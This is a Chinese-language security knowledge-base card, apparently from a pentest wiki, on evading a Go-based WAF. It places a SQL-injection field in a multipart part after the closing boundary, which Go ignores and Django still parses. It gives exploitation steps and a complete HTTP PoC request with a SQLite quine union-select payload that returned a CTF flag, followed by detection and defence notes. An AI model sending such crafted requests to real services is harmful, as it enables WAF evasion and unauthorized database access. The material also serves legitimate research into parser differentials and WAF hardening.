---
id: web-generic-sqli-multipart-trailing-part-after-closing-boundary
title: multipart 闭合边界后的游离 part：Go ParseMultipartForm 忽略、Django MultiPartParser 仍解析出 password，WAF 检查不到的 SQLi 字段
type: scenario
domain: web
path: web/generic/sqli
technique: multipart-trailing-part-after-closing-boundary-parser-differential
tags:
- web
- sqli
- waf-bypass
- multipart
- parser-differential
- golang
- django
- boundary
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1054
  verified_at: '2026-12-10T22:00:06+08:00'
  notes: 已对照原文与全部6张图核对（图08 views.py raw() 拼接与 assert password==users[0].password；图10 main.go multipart/form-data 走 ParseMultipartForm(65535)；图12 Burp 报文 password part 位于 ------test-- 闭合边界之后、Content-Length 359、响应 flag{...}）。机制本地独立复现：Django 6.0.1 MultiPartParser 解析同构造得 {username:[admin],password:[222\r\n]}，正常构造对照 password:[222]，与卡片一致；源码核对 BoundaryIter/Parser 在找到 --boundary-- 后 unget 其后续字节，parse_boundary_stream 跳过 -- 行并把 Content-Disposition 收为字段，机制描述准确。--force append 理由成立：既有 duplicate-content-disposition 卡为同一 part 两条头（filename 致 Go 归文件）、boundary 混淆卡为边界取值差异，本卡为闭合边界后游离 part，PoC/机制/修复点均不同。dup-scan 无涉及本卡 pair。未验证点：Go 侧未本地复跑 ParseMultipartForm（依据 mime/multipart 语义与原文截图）。
url: /docs/web/generic/sqli/web-generic-sqli-multipart-trailing-part-after-closing-boundary/
draft: false
kb_aliases:
- 闭合边界后追加 part
- --boundary-- 之后的参数
- Go/Django multipart 解析差异
- WAF ParseMultipartForm 绕过
- Django 宽容解析游离 part
- 游离 Content-Disposition
---

## 一句话结论

当前置 Go WAF 用 `r.ParseMultipartForm` 解析参数并做关键字检查时，把注入参数写成闭合边界 `--boundary--` 之后的「游离 part」（只写一行 `Content-Disposition` 头 + 正文）：Go 的 `mime/multipart` 在闭合边界处结束解析、WAF 只看到 `username`；后端 Django 的 `MultiPartParser` 把闭合边界行也当作分隔符继续解析后续头部与正文，把 `password` 收进 `request.POST`，注入 payload 原样进入拼接 SQL（本例返回 flag）。

## 原理

- **two parsers, two views**：WAF（Go）与业务（Django）各自实现 multipart 解析；对「闭合边界之后还有内容」这种畸形报文，Go 认为请求体已结束，Django 继续解析，于是同一字节流产生两份不同的参数视图——WAF 检查的那份里没有注入参数，后端执行的那份里有。
- **Go 侧**：`r.ParseMultipartForm` 使用 `mime/multipart.Reader`；`--boundary--` 是结束分隔符，读取到它即返回 EOF，其后的字节不会被解析成任何 part，因此 `r.PostForm`/`r.Form` 中只有正常 part 的 `username`，WAF 的 SQLi 正则检查不到 `password` 的值。
- **Django 侧**：`MultiPartParser` 逐行查找 `--boundary` 分隔行；闭合分隔符 `--boundary--` 同样匹配该模式，解析器不把它当作终止符，而是继续按「Content-Disposition 头 + 空行 + 正文」解析后续内容，直到流结束——游离的 `Content-Disposition: form-data; name="password";` 与正文因此成为 `request.POST['password']`。本地以 Django `MultiPartParser` 实测：该构造解析结果为 `{'username': ['admin'], 'password': ['222\r\n']}`（正常 multipart 对照为 `password: ['222']`）。
- **尾部 CRLF 的影响**：游离 part 没有闭合边界，正文会一直读到流尾，字段值末尾带上 `\r\n`；注入 payload 以 `-- ` 注释结尾，注释吞掉剩余内容，因此不影响 SQL 语义。
- **与同类解析差异的区别**：本卡是「闭合边界之后的内容如何处理」；重复 `Content-Disposition` 头（Go 当文件、Django 当字段）、`boundary=` 参数混淆（WAF 与后端取不同边界）、`charset=ibm037` 编码等是另外的构造，触发与 PoC 均不同。

## 触发条件

- 前置 WAF/代理使用 Go `ParseMultipartForm`（或同类「在闭合边界停止」的解析器）解析请求体，并只遍历 `PostForm`/`Form` 检查注入关键字；
- 后端使用 Django（或同样会继续解析闭合边界后内容的 multipart 解析器），并把 `request.POST` 参数拼接进 SQL；
- 注入点位于请求体参数，攻击者可控制完整原始报文；
- 目标接口对畸形 multipart 不做直接拒绝。

## 利用步骤

1. 确认 WAF 存在：正常参数带注入 payload 被拦截，且 WAF 代码/行为显示其对 `multipart/form-data` 走 `ParseMultipartForm`。
2. 构造畸形 multipart：`username` 放在正常 part；在闭合边界 `--boundary--` 之后另起一行写 `Content-Disposition: form-data; name="password";`、空行、正文。
3. 先用无害值验证解析差异：Go/WAF 侧只看到 `username`，Django 侧同时收到 `password`（原文对照：Go 返回 `username = admin`，Django 返回 `username = admin, password = 222`）。
4. 把 `password` 正文换成注入 payload（本例为满足登录强比较的 quine，也可用普通 UNION）；提交后后端拼接执行，返回查询结果/flag。
5. 若被拦，叠加同类解析差异变体（重复 Content-Disposition、boundary 混淆、charset 编码）继续试探。

## PoC

```http
POST /flag/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----test
Content-Length: 359

------test
Content-Disposition: form-data; name="username"

admin
------test--
Content-Disposition: form-data; name="password";

1' union select 1,2,replace(replace('1" union select 1,2,replace(replace(".",char(34),char(39)),char(46),".")-- ',char(34),char(39)),char(46),'1" union select 1,2,replace(replace(".",char(34),char(39)),char(46),".")-- ')-- 
```

```text
# WAF(Go ParseMultipartForm)视角：只解析出 username=admin，password 及其 payload 不在检查范围
# Django 视角：password = 上述 quine payload（尾部含 CRLF，被 -- 注释吞掉）
# 响应："flag{...}"
```

```text
# Django MultiPartParser 本地验证（同构造，无害值）：
# 解析结果 {'username': ['admin'], 'password': ['222\r\n']}
# 正常 multipart（闭合边界前）对照：{'username': ['admin'], 'password': ['222']}
```

## 变体与关联

- 重复 `Content-Disposition` 头（第一条带 filename）：Go 把 part 归为文件跳过、Django 当表单字段收下，见 [[web-generic-sqli-duplicate-content-disposition-multipart-parser-differential]]。
- `boundary=` 参数混淆/多 boundary 声明/Content-Type 切换：WAF 与后端取不同边界或不同解析器，见 [[web-generic-sqli-waf-multipart-parser-differential-bypass]]。
- 请求体按 `charset=ibm037` 编码绕过 WAF，见 [[web-generic-sqli-charset-ibm037-urlencoded-body-waf-bypass]]。
- 载荷侧：本例 password 用 SQLite 自引用 replace/char quine 满足 `assert password == users[0].password`，见 [[web-generic-sqli-sqlite-replace-char-quine-raw-assert]]。
- 边界：WAF 与后端共用同一解析器、对闭合边界后仍有数据直接拒绝、或后端不做 multipart 解析时失效；根本防御仍是参数化查询。

## 检测与防御

- **WAF 侧**：multipart 报文若在最终边界 `--boundary--` 之后仍出现 `Content-Disposition`/头部或非空字节，应直接拒绝并告警；必须与后端使用一致的解析器并同时检查 `MultipartForm.File` 与 `PostForm`。
- **后端侧**：使用严格 multipart 解析器或对畸形报文返回 400；参数化查询，禁止 `raw()`/字符串拼接 SQL。
- **检测信号**：同一请求中 `--boundary--` 后仍有 part 头；WAF 放行但后端出现 `password`/业务参数执行了 SQL 异常或返回敏感数据；登录接口响应异常。
